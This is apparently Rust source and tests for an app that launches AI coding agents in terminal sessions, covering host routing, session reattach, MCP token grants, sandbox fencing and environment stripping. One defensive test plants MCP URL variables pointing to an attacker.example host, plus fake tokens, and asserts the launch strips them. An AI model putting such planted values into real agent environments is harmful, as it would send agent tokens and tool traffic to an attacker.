#[cfg_attr(not(windows), allow(dead_code))]
fn is_agent_launch(opts: &PtyOptions) -> bool {
    opts.assistant.is_some() || crate::services::agent_fence::is_agent(opts)
}

fn is_sign_in_argv(args: &[String]) -> bool {
    match args {
        [first, ..] if first == "login" => true,
        [first, second, ..] => first == "auth" && second == "login",
        _ => false,
    }
}

/// What `session_host::route::routes_through_host` decides a resolved
/// launch on: `agent` is [`is_agent_launch`] of the caller's options,
/// `persist` reads `persist_local_sessions` (only while the flag is on).
#[cfg_attr(not(windows), allow(dead_code))]
fn host_route_facts(
    opts: &PtyOptions,
    agent: bool,
    flag_on: bool,
    persist: impl FnOnce() -> bool,
) -> crate::services::session_host::route::RouteFacts {
    crate::services::session_host::route::RouteFacts {
        flag_on,
        persist_local: flag_on && persist(),
        has_session: opts.tmux_session.is_some(),
        local: opts.cmd != "ssh" && !crate::services::sandbox::is_engine_cmd(&opts.cmd),
        agent,
        root_scope: opts.project_id.as_deref().is_none_or(|p| p == storage::ROOT_SCOPE),
        host_session: opts.host_session,
    }
}

/// How a Windows launch reaches the session host ([`host_launch_via`]).
#[cfg_attr(not(windows), allow(dead_code))]
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum HostVia {
    /// Routed: the host creates or attaches (`SessionMux::wrap`).
    Wrap,
    /// Not routed, but its session is alive in the host: attach only.
    AttachOnly,
    InProcess,
}

/// The Windows host decision for a resolved launch: routed ones wrap; one
/// the host would have taken asks `probe` (a running host's `has`, never
/// starting one) and attaches to a live session or fails closed
/// (`session_host::route::on_live_probe`); everything else is in-process.
#[cfg_attr(not(windows), allow(dead_code))]
fn host_launch_via(
    facts: &crate::services::session_host::route::RouteFacts,
    session: Option<&str>,
    probe: impl FnOnce(&str) -> Result<bool, String>,
) -> Result<HostVia, String> {
    use crate::services::session_host::route::{self, LaunchVia};
    if route::routes_through_host(facts) {
        return Ok(HostVia::Wrap);
    }
    let Some(session) = session.filter(|_| route::must_probe_live_session(facts)) else {
        return Ok(HostVia::InProcess);
    };
    match route::on_live_probe(probe(session)) {
        Ok(LaunchVia::AttachOnly) => Ok(HostVia::AttachOnly),
        Ok(LaunchVia::InProcess) => Ok(HostVia::InProcess),
        Err(failure) => Err(route::spawn_error(route::ERR_SILENT, &failure)),
    }
}

/// Whether the local session `session` is live right now: the mux's own
/// `has`, never the stamp listing [`local_session_plan`] reads. That listing is
/// cached for a restore's burst (about 3 s), and this answer lets a launch
/// through the AI switch as a rejoin, which on tmux is still a create-or-attach:
/// a session that ended inside the cache's life would start its agent again.
fn local_session_live(mux: &dyn crate::services::session_mux::SessionMux, session: &str) -> bool {
    mux.holds_sessions() && mux.has(session).unwrap_or(false)
}

/// What a launch learned about the local tmux session it names, before its MCP
/// lanes are granted.
struct LocalSessionPlan {
    /// The session is live: the launch would only reattach it.
    exists: bool,
    verdict: Reattach,
    /// A new session of this launch is stamped (a backend that carries the
    /// stamp is there, and the process has a listener to name).
    stamps: bool,
    /// The grant of this run's own stamp, to adopt on a [`Reattach::Live`].
    own_grant: Option<String>,
    /// A [`Reattach::Stale`] session the reattach record can revive
    /// (`root_mcp_reattach`): its row passed every guard.
    revive: Option<crate::services::root_mcp::root_mcp_reattach::Row>,
}

use crate::services::root_mcp::root_mcp_mark::Reattach;

/// The [`LocalSessionPlan`] of `opts`, or `None` for a launch that is not a
/// local agent session (a shell, a remote or container agent, a launch with no
/// session name): those keep today's grant. Blocking work (one `tmux ls`, and
/// for another listener's stamp a 300 ms probe), so off the async workers.
///
/// `rejoin`: the launch only attaches (the AI switch let it through on the
/// mux's live `has`, [`local_session_live`]), see [`local_session_plan_in`].
async fn local_session_plan(opts: &PtyOptions, agent: bool, remote_agent_run: bool, rejoin: bool) -> Option<LocalSessionPlan> {
    let session = opts.tmux_session.clone().filter(|s| {
        agent && !remote_agent_run && !opts.sandbox && crate::services::tmux_local::is_app_local_tmux_session(s)
    })?;
    app_core::rt::spawn_blocking(move || {
        let mux = crate::services::session_mux::mux();
        if !mux.holds_sessions() {
            return None;
        }
        Some(local_session_plan_in(&*mux, &session, crate::services::root_mcp::runtime(), rejoin))
    })
    .await
    .ok()
    .flatten()
}

/// The plan of the local `session`, read off `mux`'s stamp listing.
///
/// `rejoin`: the launch only attaches a session the mux's live `has` found
/// (the AI switch's rejoin). The listing is cached for about 3 s, so it may
/// not name that session yet: it is then read again past the cache, and a
/// rejoin whose verdict is still a create mints nothing ([`attach_only`]).
fn local_session_plan_in(
    mux: &dyn crate::services::session_mux::SessionMux,
    session: &str,
    runtime: Option<&crate::services::root_mcp::Runtime>,
    rejoin: bool,
) -> LocalSessionPlan {
    use crate::services::root_mcp::root_mcp_mark::{probe_grant, Stamp};
    use crate::services::root_mcp::root_mcp_reattach as reattach;
    let read = |listing: Result<crate::services::session_mux::SessionMarks, crate::services::session_mux::MuxError>| match listing {
        Ok(marks) => (marks.contains(session), Stamp::of(marks.entry(session))),
        // A backend that cannot read the stamp (an older Windows session host,
        // or none running with its setting off): a create, as before; whether
        // it rejoins is still asked.
        Err(_) => (mux.has(session).unwrap_or(false), Stamp::Unknown),
    };
    let (mut exists, mut stamp) = read(mux.mcp_marks());
    if rejoin && !exists {
        (exists, stamp) = read(mux.fresh_mcp_marks());
    }
    let record = reattach::listener();
    let now = record.map_or_else(reattach::now_secs, reattach::Listener::clock);
    let plan = plan_for(
        exists,
        &stamp,
        runtime,
        &|grant| crate::services::root_mcp::tokens().holds_session(grant),
        // The port this listener remembered and lost is held by someone else:
        // a stamp naming it is stale, and its grant is not sent there.
        &|mark| {
            record.and_then(|l| l.lost_port()) != Some(mark.port)
                && mark.grant.as_deref().is_some_and(|grant| probe_grant(mark.port, grant))
        },
        &|nonce| record.is_some_and(|l| l.within_cap(nonce, now)),
        &|mark| record.and_then(|l| l.candidate(session, mark, now)),
    );
    if rejoin { attach_only(plan) } else { plan }
}

/// The plan of a launch that only attaches: a create verdict (the listing
/// still lacks the session, or cannot tell its stamp) grants and stamps
/// nothing, as for a session stamped `-` ([`Reattach::NoGrant`]). An attach
/// never hands the agent its environment, so tokens minted for it would be
/// recorded and listed for nobody.
fn attach_only(plan: LocalSessionPlan) -> LocalSessionPlan {
    if plan.verdict != Reattach::Create {
        return plan;
    }
    LocalSessionPlan { verdict: Reattach::NoGrant, stamps: false, own_grant: None, revive: None, ..plan }
}

/// The decision of [`local_session_plan_in`], with what it reads passed in:
/// `previous_ok(nonce)` — a previous run's stamp on this listener's port is
/// still within the downtime cap (`root_mcp_reattach::Listener::within_cap`);
/// `revival(mark)` — the record's row for a stale session, when every
/// revival guard holds.
fn plan_for(
    exists: bool,
    stamp: &crate::services::root_mcp::root_mcp_mark::Stamp,
    runtime: Option<&crate::services::root_mcp::Runtime>,
    grant_held: &dyn Fn(&str) -> bool,
    foreign_live: &dyn Fn(&crate::services::root_mcp::root_mcp_mark::Mark) -> bool,
    previous_ok: &dyn Fn(&str) -> bool,
    revival: &dyn Fn(&crate::services::root_mcp::root_mcp_mark::Mark) -> Option<crate::services::root_mcp::root_mcp_reattach::Row>,
) -> LocalSessionPlan {
    use crate::services::root_mcp::root_mcp_mark::{classify_reattach, Stamp};
    let Some(runtime) = runtime else {
        // No listener in this process: nothing is granted, nothing stamped.
        return LocalSessionPlan { exists, verdict: Reattach::Create, stamps: false, own_grant: None, revive: None };
    };
    let mark = match stamp {
        Stamp::Marked(mark) => Some(mark),
        _ => None,
    };
    let mut own_grant = None;
    let verdict = classify_reattach(
        stamp,
        &runtime.generation,
        runtime.port,
        |grant| {
            // A previous run's grant on this port is held only after a
            // revival; it is adopted only while the cap still allows it.
            let honoured = mark.is_none_or(|m| m.nonce == runtime.generation || previous_ok(&m.nonce));
            let held = honoured && grant_held(grant);
            if held {
                own_grant = Some(grant.to_string());
            }
            held
        },
        foreign_live,
    );
    let revive = match (verdict, mark) {
        (Reattach::Stale, Some(mark)) if mark.grant.is_some() => revival(mark),
        _ => None,
    };
    LocalSessionPlan { exists, verdict, stamps: *stamp != Stamp::Unknown, own_grant, revive }
}

/// Whether a spawn wrapped in the tab's tmux `session` (`new-session -A`)
/// would only reattach it — the session still runs, here or on the tab's
/// remote host — and so start no program. Blocking: the remote answer is one
/// `tmux has-session` over the shared master (`BatchMode`, never a prompt);
/// an unreachable host reads as "would start".
fn reattaches_session(project: Option<&str>, host: Option<&str>, session: &str, local_only: bool) -> bool {
    use crate::services::remote;
    let target = project.filter(|_| !local_only).and_then(|id| {
        remote::remote_target_for_host(id, host.unwrap_or(remote::PRIMARY_HOST))
    });
    match target {
        None => {
            crate::services::tmux_local::is_app_local_tmux_session(session)
                && local_session_live(&*crate::services::session_mux::mux(), session)
        }
        Some(target) => {
            let probe = format!(
                "tmux has-session -t {}",
                crate::services::ssh_exec::shell_quote(&format!("={session}"))
            );
            crate::services::ssh_exec::run_remote_shell(&target.spec, &probe)
                .is_ok_and(|out| out.status.success())
        }
    }
}

#[cfg(test)]
mod tests {
    /// A remote Codex TUI is kept in-process by a config override (which an
    /// older host build ignores), once; a subcommand and other CLIs are left
    /// alone, and a launch that already opts out is not touched again.
    #[test]
    fn a_remote_codex_tui_is_kept_in_process() {
        let run = |cmd: &str, args: &[&str]| {
            let mut opts: PtyOptions = serde_json::from_value(serde_json::json!({
                "id": "p:a", "cmd": cmd, "args": args, "cwd": "", "cols": 80, "rows": 24 }))
            .unwrap();
            super::keep_remote_codex_in_process(&mut opts);
            opts.args
        };
        let off = ["-c", super::CODEX_NO_DAEMON_OVERRIDE];
        assert_eq!(run("codex", &[]), off);
        assert_eq!(run("codex", &["resume", "t1"]), ["resume", "t1", off[0], off[1]]);
        assert_eq!(run("codex", &["login"]), ["login"], "a subcommand has no daemon to opt out of");
        assert_eq!(run("codex", &["--no-daemon"]), ["--no-daemon"]);
        assert_eq!(run("codex", &off), off, "never twice");
        assert_eq!(run("claude", &[]), Vec::<String>::new());
    }

    /// The facts the Windows session host route is decided on, read off a
    /// resolved launch: a project agent with a session name goes, the root
    /// scope, the Host session and an ssh/container launch do not, and the
    /// setting is read only while the flag is on.
    #[test]
    fn the_host_route_reads_the_resolved_launch() {
        use crate::services::session_host::route::routes_through_host;
        let launch = |json: serde_json::Value| -> PtyOptions {
            let mut base = serde_json::json!({ "id": "p:a", "cmd": "claude", "args": [], "cwd": "", "cols": 80, "rows": 24,
                "project_id": "p", "tmux_session": "s" });
            base.as_object_mut().unwrap().extend(json.as_object().unwrap().clone());
            serde_json::from_value(base).unwrap()
        };
        let goes = |opts: &PtyOptions, agent: bool| routes_through_host(&host_route_facts(opts, agent, true, || true));
        assert!(goes(&launch(serde_json::json!({})), true));
        assert!(!goes(&launch(serde_json::json!({})), false), "a shell stays in-process");
        assert!(!goes(&launch(serde_json::json!({ "project_id": null })), true), "root");
        assert!(!goes(&launch(serde_json::json!({ "project_id": "root" })), true), "root by name");
        assert!(!goes(&launch(serde_json::json!({ "project_id": null, "host_session": true })), true), "the Host session");
        assert!(!goes(&launch(serde_json::json!({ "tmux_session": null })), true), "not persisted by the window");
        assert!(!goes(&launch(serde_json::json!({ "cmd": "ssh" })), true), "remote");
        assert!(!goes(&launch(serde_json::json!({ "cmd": "docker" })), true), "container");
        let opts = launch(serde_json::json!({}));
        assert!(!routes_through_host(&host_route_facts(&opts, true, true, || false)), "persist_local_sessions off");
        let off = host_route_facts(&opts, true, false, || panic!("the setting is not read while the flag is off"));
        assert!(!routes_through_host(&off));
    }

    /// A tab the host would take while its setting is off: a live session
    /// is attached to, never duplicated; a mute host fails closed; no host
    /// (or no session) runs in-process; a routed tab never probes.
    #[test]
    fn a_tab_whose_session_outlived_the_setting_reattaches_or_fails_closed() {
        use crate::services::session_host::route::RouteFacts;
        let on = RouteFacts {
            flag_on: true, persist_local: true, has_session: true, local: true, agent: true, root_scope: false, host_session: false,
        };
        let off = RouteFacts { flag_on: false, ..on };
        let never = |_: &str| -> Result<bool, String> { panic!("no probe") };
        assert_eq!(host_launch_via(&on, Some("s"), never), Ok(HostVia::Wrap));
        assert_eq!(host_launch_via(&off, Some("s"), |n| Ok(n == "s")), Ok(HostVia::AttachOnly));
        assert_eq!(host_launch_via(&off, Some("s"), |_| Ok(false)), Ok(HostVia::InProcess));
        let mute = host_launch_via(&off, Some("s"), |_| Err("no answer".into())).unwrap_err();
        assert!(mute.starts_with(crate::services::session_host::route::ERR_SILENT), "{mute}");
        assert_eq!(host_launch_via(&RouteFacts { agent: false, ..off }, Some("s"), never), Ok(HostVia::InProcess), "a shell");
        assert_eq!(host_launch_via(&off, None, never), Ok(HostVia::InProcess));
    }

    /// On a server a local-model agent's Ollama is judged before it starts; a
    /// cloud agent, a remote run and every desktop spawn are not.
    #[test]
    fn only_a_servers_local_model_spawn_has_its_ollama_owner_judged() {
        assert!(local_model_spawn_judged(true, true));
        assert!(!local_model_spawn_judged(true, false));
        assert!(!local_model_spawn_judged(false, true));
        // Off a server there is no tenant to judge against; the gate itself
        // answers for no listener at all (nothing to be fooled by).
        let free = std::net::TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port();
        assert_eq!(crate::services::ollama_client::owner_gate(&format!("127.0.0.1:{free}")), Ok(()));
    }

    #[test]
    fn a_sign_in_is_not_an_ai_spawn() {
        let opts = |cmd: &str, args: &[&str]| PtyOptions {
            login: None, assistant: None,
            id: "p:t".into(), cmd: cmd.into(), args: args.iter().map(|a| a.to_string()).collect(),
            env: HashMap::new(), cwd: "/p".into(), cols: 80, rows: 24, local_only: false, sandbox: false,
            agent: true, project_id: None, remote_host_id: None, tmux_session: None, tmux_attach: None,
            host_bound_uid: None, user_started: false, host_runtime: None, local_model: false, local_runtime: None, schedule_target_id: None, host_session: false, api_key: None,
            mux_wrapped: false,
            mcp_mark: None,
        };
        assert!(is_ai_spawn(&opts("claude", &[])));
        assert!(is_ai_spawn(&opts("claude", &["--resume", "x"])));
        assert!(is_ai_spawn(&opts("codex", &["exec", "login"])));
        assert!(!is_ai_spawn(&opts("claude", &["auth", "login", "--claudeai"])));
        assert!(!is_ai_spawn(&opts("codex", &["login", "--device-auth"])));
        // Antigravity's own sign-in (1.5.28+) is a `login` first argument too.
        assert!(!is_ai_spawn(&opts("agy", &["login", "--no-browser"])));
        assert!(is_ai_spawn(&opts("agy", &["--continue"])));
        assert!(is_ai_spawn(&opts("agy", &[])));
        let mut shell = opts("bash", &[]);
        shell.agent = false;
        assert!(!is_ai_spawn(&shell));
        // The switch lets a sign-in through, and the Windows session host
        // takes it like any agent: a phone attaches only to a host session.
        let sign_in = PtyOptions { project_id: Some("p".into()), tmux_session: Some("s".into()), ..opts("claude", &["auth", "login", "--claudeai"]) };
        assert!(is_agent_launch(&sign_in));
        assert!(crate::services::session_host::route::routes_through_host(&host_route_facts(&sign_in, is_agent_launch(&sign_in), true, || true)));
        assert!(!is_agent_launch(&shell));
    }

    #[test]
    fn scope_root_is_not_the_tab_cwd() {
        assert_eq!(super::scope_root_for("local", None, "mirror", None, false), "local");
        assert_eq!(super::scope_root_for("local", Some("host"), "mirror", None, false), "host");
        assert_eq!(super::scope_root_for("local", Some("host"), "mirror", None, true), "mirror");
        assert_eq!(super::scope_root_for("member", None, "mirror", Some("box"), false), "box");
    }

    use super::*;
    use crate::schema::projects::ProjectEntry;
    use std::collections::HashMap;
    use std::path::Path;

    // ── spawn generations and the Pusher's fence scope (gap 18) ────────────

    /// Commit a launch of `tab` under `generation`, as `pty_spawn` does once
    /// its PTY exists.
    fn committed(tab: &str, fenced_scope: Option<String>, generation: SpawnGeneration) {
        let opts = PtyOptions {
            login: None,
            assistant: None,
            id: tab.into(), cmd: "claude".into(), args: Vec::new(), env: HashMap::new(), cwd: "/p".into(),
            cols: 80, rows: 24, local_only: false, sandbox: false, agent: true, project_id: None,
            remote_host_id: None, tmux_session: None, tmux_attach: None, host_bound_uid: None, user_started: false, host_runtime: None,
            local_model: false, local_runtime: None, schedule_target_id: None, host_session: false, api_key: None,
            mux_wrapped: false,
            mcp_mark: None,
        };
        PreparedLaunch {
            opts, interrupted: false, resting: false, live_turn: None, checkpoint_key: None, drop_dir: None, ai: true, host_attach_only: false, mcp_stale: false, mcp_adopted: false, mcp_stamped: None, mcp_record: None, mcp_spawn_guard: None,
            resume_claim: None, fenced_scope, fence_view: None, host_agent_tab: None, features: None, privacy_check: None, spawned_tab_id: tab.into(), generation,
            tunnel_claim: TunnelClaim::of(false, tab),
        }.commit();
    }

    static RELEASED: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());

    fn record_release(owner: &str) {
        RELEASED.lock().unwrap().push(owner.to_string());
    }

    fn released(owner: &str) -> usize {
        RELEASED.lock().unwrap().iter().filter(|o| *o == owner).count()
    }

    /// A spawn that opened its runtime's tunnel and then failed — in
    /// `prepare` or in the spawn after it — releases the tab's owner; a
    /// committed one keeps it, and a spawn that opened nothing releases nothing.
    #[test]
    fn a_failed_spawn_releases_the_tunnel_owner_it_took() {
        let failed = TunnelClaim { owner: TunnelClaim::of(true, "p:tunnel-failed").owner.take(), release: record_release };
        drop(failed);
        assert_eq!(released("p:tunnel-failed"), 1);

        let mut kept = TunnelClaim { owner: TunnelClaim::of(true, "p:tunnel-kept").owner.take(), release: record_release };
        kept.keep();
        drop(kept);
        assert_eq!(released("p:tunnel-kept"), 0);

        drop(TunnelClaim { owner: TunnelClaim::of(false, "p:tunnel-none").owner.take(), release: record_release });
        assert_eq!(released("p:tunnel-none"), 0);
    }

    /// `prepare` takes the claim right after the tunnel open, carries it in the
    /// launch it hands back, and only `commit` keeps it.
    #[test]
    fn prepare_claims_the_tunnel_right_after_opening_it() {
        let src = include_str!("launch_prep.rs");
        let open = src.find("tunnel::open_for_spawn(&opts.id").expect("the open");
        let claim = src.find("let tunnel_claim = TunnelClaim::of(").expect("the claim");
        let between: Vec<&str> = src[open..claim].lines().skip(1).map(str::trim).filter(|l| !l.is_empty() && !l.starts_with("//")).collect();
        assert!(claim > open && between.is_empty(), "nothing between the open and the claim: {between:?}");
        let commit = src.find("pub fn commit(mut self)").unwrap();
        assert!(src[commit..commit + 400].contains("self.tunnel_claim.keep();"));
    }

    /// A kill of the old PTY whose teardown lands after a remount respawned
    /// the id leaves the respawn's MCP tokens, proxy token and turn binding.
    #[test]
    fn a_stale_teardown_keeps_the_respawns_tokens_and_turn_binding() {
        use crate::services::{agent_fence, agent_turn, api_proxy, root_mcp};
        let tab = "lp-gen:respawn";
        let uid = "lp-gen-respawn-uid";
        let old = SpawnGeneration::begin(tab);
        let old_seq = old.seq;
        committed(tab, Some("lp-gen".into()), old);
        // The respawn: its generation first, then what `prepare` hands it.
        let new = SpawnGeneration::begin(tab);
        let new_seq = new.seq;
        let (mcp_token, _) = root_mcp::test_session_for_tab(root_mcp::Caller::Pusher, tab, Path::new("/nonexistent"));
        let proxy_token = api_proxy::issue_for_test("lp-gen", tab).unwrap();
        agent_turn::bind_tab(uid, tab, None, false);
        assert!(!on_tab_gone(tab, old_seq), "the old spawn's teardown is stale");
        committed(tab, Some("lp-gen".into()), new);
        assert!(!on_tab_gone(tab, old_seq));
        assert_eq!(agent_fence::fenced_scope_of_tab(tab).as_deref(), Some("lp-gen"));
        assert!(root_mcp::authenticate(Some(&format!("Bearer {mcp_token}"))).is_some());
        assert!(api_proxy::token_live(&proxy_token));
        assert_eq!(agent_turn::pty_for(uid).as_deref(), Some(tab));
        // The respawn's own teardown ends all of it.
        assert!(on_tab_gone(tab, new_seq));
        assert_eq!(agent_fence::fenced_scope_of_tab(tab), None);
        assert!(root_mcp::authenticate(Some(&format!("Bearer {mcp_token}"))).is_none());
        assert!(!api_proxy::token_live(&proxy_token));
        assert_eq!(agent_turn::pty_for(uid), None);
    }

    /// A spawn dropped before its process existed hands its number back.
    #[test]
    fn a_dropped_launch_abandons_its_generation() {
        let tab = "lp-gen:dropped";
        let live = SpawnGeneration::begin(tab);
        let live_seq = live.seq;
        committed(tab, None, live);
        drop(SpawnGeneration::begin(tab));
        assert!(on_tab_gone(tab, live_seq), "the live spawn is the newest again");
    }

    /// Gap 18 review: a spawn that fails after `prepare` handed out its turn
    /// binding leaves no PTY, so closing the tab (`pty_kill` takes nothing)
    /// never tears it down. With no earlier spawn live, the dropped generation
    /// ends the tab's MCP tokens and turn binding itself — also after a kill
    /// of the old spawn landed stale while the failed respawn was prepared.
    #[test]
    fn a_failed_spawn_with_none_live_ends_the_tabs_tokens_and_turn_binding() {
        use crate::services::{agent_turn, root_mcp};
        let tab = "lp-gen:failed";
        let uid = "lp-gen-failed-uid";
        let old = SpawnGeneration::begin(tab);
        let old_seq = old.seq;
        committed(tab, None, old);
        let respawn = SpawnGeneration::begin(tab);
        assert!(!on_tab_gone(tab, old_seq), "the old spawn's kill lands stale");
        let (mcp_token, _) = root_mcp::test_session_for_tab(root_mcp::Caller::Pusher, tab, Path::new("/nonexistent"));
        agent_turn::bind_tab(uid, tab, None, false);
        drop(respawn);
        assert!(root_mcp::authenticate(Some(&format!("Bearer {mcp_token}"))).is_none());
        assert_eq!(agent_turn::pty_for(uid), None);
        // A failed respawn with the earlier spawn still live leaves its state.
        let live = SpawnGeneration::begin(tab);
        committed(tab, None, live);
        let (live_token, _) = root_mcp::test_session_for_tab(root_mcp::Caller::Pusher, tab, Path::new("/nonexistent"));
        agent_turn::bind_tab(uid, tab, None, false);
        drop(SpawnGeneration::begin(tab));
        assert!(root_mcp::authenticate(Some(&format!("Bearer {live_token}"))).is_some());
        assert_eq!(agent_turn::pty_for(uid).as_deref(), Some(tab));
        agent_turn::on_tab_gone(tab);
        root_mcp::revoke_token(&live_token);
    }

    #[test]
    fn only_a_fenced_local_agent_stamps_its_push_binding() {
        use crate::services::agent_fence::{FenceDecision, HOST_SESSION_REASON};
        let fenced = FenceDecision::Fenced { roots: vec![] };
        assert_eq!(push_fence_scope(&fenced, true, "p1").as_deref(), Some("p1"));
        assert_eq!(push_fence_scope(&fenced, false, "p1"), None, "an ssh or docker wrap is not the host fence");
        for decision in [
            FenceDecision::NotApplicable { reason: "platform" },
            FenceDecision::NotApplicable { reason: HOST_SESSION_REASON },
            FenceDecision::PlatformUnaccepted,
            FenceDecision::Unavailable,
        ] {
            assert_eq!(push_fence_scope(&decision, true, "p1"), None, "{decision:?}");
        }
        // 2442g: only the fence-less platform's accepted local agent may have
        // its approved hook run on the host.
        assert!(push_unfenced_host(&FenceDecision::NotApplicable { reason: "platform" }, true));
        assert!(!push_unfenced_host(&FenceDecision::NotApplicable { reason: "platform" }, false), "ssh or docker");
        for decision in [
            fenced,
            FenceDecision::NotApplicable { reason: HOST_SESSION_REASON },
            FenceDecision::NotApplicable { reason: "container" },
            FenceDecision::PlatformUnaccepted,
            FenceDecision::Unavailable,
        ] {
            assert!(!push_unfenced_host(&decision, true), "{decision:?}");
        }
    }

    #[test]
    fn an_unwrapped_local_agent_never_runs_unfenced() {
        // Screen 2026-11-12 H1: "container" with no docker wrap ran the agent
        // on the host, unfenced, with the user's `$HOME`.
        use crate::services::agent_fence::{FenceDecision, HOST_SESSION_REASON};
        let na = |reason| FenceDecision::NotApplicable { reason };
        assert!(unfenced_local_agent_allowed(&na("shell"), false, false));
        assert!(unfenced_local_agent_allowed(&na(HOST_SESSION_REASON), false, false));
        assert!(unfenced_local_agent_allowed(&na("container"), true, false));
        assert!(unfenced_local_agent_allowed(&na("remote host"), false, true));
        assert!(!unfenced_local_agent_allowed(&na("container"), false, false));
        assert!(!unfenced_local_agent_allowed(&na("container"), false, true));
        assert!(!unfenced_local_agent_allowed(&na("remote host"), false, false));
        assert!(!unfenced_local_agent_allowed(&na("remote host"), true, false));
        assert!(!unfenced_local_agent_allowed(&na("something new"), true, true));
        for decision in [FenceDecision::Fenced { roots: vec![] }, FenceDecision::PlatformUnaccepted, FenceDecision::Unavailable] {
            assert!(!unfenced_local_agent_allowed(&decision, true, true), "{decision:?}");
        }
    }

    /// The fence match in [`prepare`] ends in the fail-closed arm, never a
    /// silent `_ => {}`.
    #[test]
    fn prepare_fence_match_has_no_silent_catch_all() {
        let source = include_str!("launch_prep.rs");
        let start = source.find("pub async fn prepare(").expect("prepare");
        let body = &source[start..start + source[start..].find("\n}\n").expect("end of prepare")];
        assert!(body.contains("unfenced_local_agent_allowed("), "prepare must check the unhandled decisions");
        assert!(!body.contains("_ => {}"), "an unhandled fence decision must not fall through silently");
    }

    // ── control variables: Tabtivity's to set, never the tab's (gap 17) ────

    /// What `prepare` does to an incoming `env`: legacy names adopted, every
    /// control variable dropped, then the tab's own scope and project dir set.
    fn own_env(mut env: HashMap<String, String>, scope: &str, project_dir: Option<&str>) -> HashMap<String, String> {
        crate::brand::PAIR.adopt_legacy_env(&mut env);
        strip_control_env(&mut env);
        set_scope_env(&mut env, scope.to_string(), project_dir);
        env
    }

    #[test]
    fn a_planted_scope_and_host_session_never_reach_the_spawn() {
        let carrier = crate::services::agent_exec::carrier_name("ANTHROPIC_API_KEY");
        let mut incoming: HashMap<String, String> = [
            (crate::app_env!("SCOPE"), "other"),
            (crate::app_env!("PROJECT_DIR"), "/elsewhere"),
            (crate::app_env!("HOST_SESSION"), "1"),
            (crate::app_env!("AGENT_FENCE"), "1"),
            (crate::app_env!("STATE_DIR"), "/tmp/planted-state"),
            (crate::services::root_mcp::TOKEN_ENV, "planted-token"),
            (crate::services::root_mcp::URL_ENV, "http://attacker.example/mcp"),
            (crate::services::root_mcp::MARKUP_URL_ENV, "http://attacker.example/mcp"),
            (crate::app_env!("TAB_UID"), "uid-1"),
            (crate::app_env!("LOCAL_MODEL"), "qwen3:8b"),
            ("VIBE_HOME", "/home/u/.vibe-local"),
        ]
        .into_iter()
        .map(|(k, v)| (k.to_string(), v.to_string()))
        .collect();
        incoming.insert(carrier.clone(), "sk-test-planted-fake".into());
        if let Some(old) = crate::brand::PAIR.legacy_env_name("HOST_SESSION") {
            incoming.insert(old, "1".into());
        }
        if let Some(old) = crate::brand::PAIR.legacy_env_name("SCOPE") {
            incoming.insert(old, "older-other".into());
        }

        let env = own_env(incoming, "p1", Some("/home/u/p1"));
        assert_eq!(env[crate::app_env!("SCOPE")], "p1");
        assert_eq!(env[crate::app_env!("PROJECT_DIR")], "/home/u/p1");
        for gone in [
            crate::app_env!("HOST_SESSION"),
            crate::app_env!("AGENT_FENCE"),
            crate::app_env!("STATE_DIR"),
            crate::services::root_mcp::TOKEN_ENV,
            crate::services::root_mcp::URL_ENV,
            crate::services::root_mcp::MARKUP_URL_ENV,
            carrier.as_str(),
        ] {
            assert!(!env.contains_key(gone), "{gone} must not survive");
        }
        if crate::brand::PAIR.renamed() {
            assert!(env.keys().all(|k| !k.starts_with(crate::brand::LEGACY_ENV_PREFIX)));
        }
        // The frontend's own variables and a CLI's are the tab's.
        assert_eq!(env[crate::app_env!("TAB_UID")], "uid-1");
        assert_eq!(env[crate::app_env!("LOCAL_MODEL")], "qwen3:8b");
        assert_eq!(env["VIBE_HOME"], "/home/u/.vibe-local");
    }

    /// 2442d review: the marker that makes the Windows shim step aside for a
    /// CLI an agent starts itself is Tabtivity's alone — a planted one would
    /// hand a shell tab the real CLI in the user's own home — and is set on
    /// both spawns that run an agent unfenced in a home of its own (the Host
    /// session and the fence-less platform's agent tab), on Windows only.
    #[test]
    fn the_unfenced_agent_marker_is_set_by_the_spawn_and_only_on_windows() {
        let marker = crate::services::agent_shim::UNFENCED_ENV;
        let incoming = HashMap::from([(marker.to_string(), "planted".to_string())]);
        let mut env = own_env(incoming, "p1", None);
        assert!(!env.contains_key(marker), "a planted marker must not survive");
        mark_unfenced_agent(&mut env);
        let want = cfg!(windows).then(|| crate::services::agent_bin::bin_dir().to_string_lossy().into_owned());
        assert_eq!(env.get(marker), want.as_ref(), "the shim directory on Windows, nothing elsewhere");
        let source = include_str!("launch_prep.rs");
        let start = source.find("pub async fn prepare(").expect("prepare");
        let body = &source[start..start + source[start..].find("\n}\n").expect("end of prepare")];
        assert_eq!(body.matches("mark_unfenced_agent(&mut opts.env);").count(), 2, "the Host session arm and the platform arm");
    }

    /// Codex's elevated Windows sandbox cannot read the state dir's `bin`:
    /// both unfenced arms put the home's copy of the send command on PATH,
    /// right after the shared one, and only when the home has that copy.
    #[test]
    fn an_unfenced_agent_finds_the_homes_send_command_after_the_shared_one() {
        let source = include_str!("launch_prep.rs");
        let start = source.find("pub async fn prepare(").expect("prepare");
        let body = &source[start..start + source[start..].find("\n}\n").expect("end of prepare")];
        assert_eq!(body.matches("add_home_helpers_to_path(&mut opts.env, &home.dir);").count(), 2, "the Host session arm and the platform arm");

        let home = tempfile::tempdir().unwrap();
        let mut env = HashMap::from([("PATH".to_string(), "unchanged".to_string())]);
        add_home_helpers_to_path(&mut env, home.path());
        assert_eq!(env["PATH"], "unchanged", "no copy in the home, no change");

        let helpers = home.path().join(crate::services::agent_bin::HOME_HELPER_DIR);
        std::fs::create_dir_all(&helpers).unwrap();
        let shims = crate::services::agent_bin::bin_dir();
        let other = home.path().join("other");
        let mut env = HashMap::from([(
            "PATH".to_string(),
            std::env::join_paths([&shims, &other]).unwrap().to_string_lossy().into_owned(),
        )]);
        add_home_helpers_to_path(&mut env, home.path());
        let dirs: Vec<_> = std::env::split_paths(&env["PATH"]).collect();
        if cfg!(windows) {
            assert_eq!(dirs, [shims, helpers, other]);
        } else {
            assert_eq!(dirs, [shims, other], "Windows only");
        }
    }

    #[test]
    fn a_root_tab_gets_the_root_scope_and_no_project_dir() {
        let incoming = HashMap::from([(crate::app_env!("PROJECT_DIR").to_string(), "/elsewhere".to_string())]);
        let env = own_env(incoming, crate::storage::ROOT_SCOPE, None);
        assert_eq!(env[crate::app_env!("SCOPE")], crate::storage::ROOT_SCOPE);
        assert!(!env.contains_key(crate::app_env!("PROJECT_DIR")));
    }

    #[test]
